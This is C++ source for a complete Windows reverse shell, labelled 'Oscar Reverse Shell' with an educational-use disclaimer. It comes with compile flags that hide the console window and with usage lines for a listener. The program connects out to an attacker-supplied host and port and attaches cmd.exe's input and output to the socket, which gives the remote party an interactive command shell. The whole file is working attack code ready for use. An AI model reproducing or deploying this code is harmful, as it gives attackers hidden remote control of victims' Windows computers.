/*
 * =====================================================
 * Oscar Reverse Shell - Windows (C++ Version)
 * For Educational & Security Research Purposes Only
 * =====================================================
 *
 * Connects back to a listener and gives it a cmd.exe session
 * with stdin/stdout/stderr redirected over the TCP socket.
 *
 * Compile:  g++ -O2 -o shell.exe shell.cpp -lws2_32 -mwindows -static
 *
 * Usage:    shell.exe <LHOST> <LPORT>
 *           or bake defaults in at compile time:
 *           g++ ... -DDEFAULT_LHOST="192.168.1.5" -DDEFAULT_LPORT=4444
 *
 * Listener: python Payloads/listeners/listener.py 0.0.0.0 4444
 */

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>

#ifndef DEFAULT_LHOST
#define DEFAULT_LHOST "YOUR_LHOST"
#endif

#ifndef DEFAULT_LPORT
#define DEFAULT_LPORT 0
#endif

int main(int argc, char *argv[]) {
    std::string host = DEFAULT_LHOST;
    int port = DEFAULT_LPORT;

    if (argc >= 3) {                       // runtime override
        host = argv[1];
        port = std::atoi(argv[2]);
    }

    if (host.empty() || port < 1 || port > 65535) {
        std::fprintf(stderr, "Usage: %s <LHOST> <LPORT>\n", argv[0]);
        return 1;
    }

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        std::fprintf(stderr, "[-] WSAStartup failed: %d\n", WSAGetLastError());
        return 1;
    }

    sockaddr_in server{};
    std::memset(&server, 0, sizeof server);
    server.sin_family = AF_INET;
    server.sin_port = htons(static_cast<unsigned short>(port));

    if (inet_pton(AF_INET, host.c_str(), &server.sin_addr) != 1) {
        // not a dotted IP -> try DNS
        addrinfo hints{}, *res = nullptr;
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        if (getaddrinfo(host.c_str(), nullptr, &hints, &res) != 0 || res == nullptr) {
            std::fprintf(stderr, "[-] Cannot resolve address: %s\n", host.c_str());
            WSACleanup();
            return 1;
        }
        server.sin_addr = reinterpret_cast<sockaddr_in *>(res->ai_addr)->sin_addr;
        freeaddrinfo(res);
    }

    // WSASocket (not socket()): the handle must be usable as stdio
    // for the cmd.exe child process.
    SOCKET sockfd = WSASocket(AF_INET, SOCK_STREAM, IPPROTO_TCP, nullptr, 0, 0);
    if (sockfd == INVALID_SOCKET) {
        std::fprintf(stderr, "[-] Socket creation failed: %d\n", WSAGetLastError());
        WSACleanup();
        return 1;
    }

    if (connect(sockfd, reinterpret_cast<sockaddr *>(&server), sizeof server) == SOCKET_ERROR) {
        std::fprintf(stderr, "[-] Connection failed: %d\n", WSAGetLastError());
        closesocket(sockfd);
        WSACleanup();
        return 1;
    }

    std::printf("[+] Connected to %s:%d\n", host.c_str(), port);

    // Spawn cmd.exe with all three standard handles attached to the socket,
    // so the listener sees a real interactive shell.
    STARTUPINFOA si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof si;
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput  = reinterpret_cast<HANDLE>(sockfd);
    si.hStdOutput = reinterpret_cast<HANDLE>(sockfd);
    si.hStdError  = reinterpret_cast<HANDLE>(sockfd);

    char cmdline[] = "cmd.exe";            // must be writable memory
    if (!CreateProcessA(nullptr, cmdline, nullptr, nullptr, TRUE,
                        0, nullptr, nullptr, &si, &pi)) {
        std::fprintf(stderr, "[-] CreateProcess failed: %lu\n", GetLastError());
        closesocket(sockfd);
        WSACleanup();
        return 1;
    }

    WaitForSingleObject(pi.hProcess, INFINITE);

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    closesocket(sockfd);
    WSACleanup();
    return 0;
}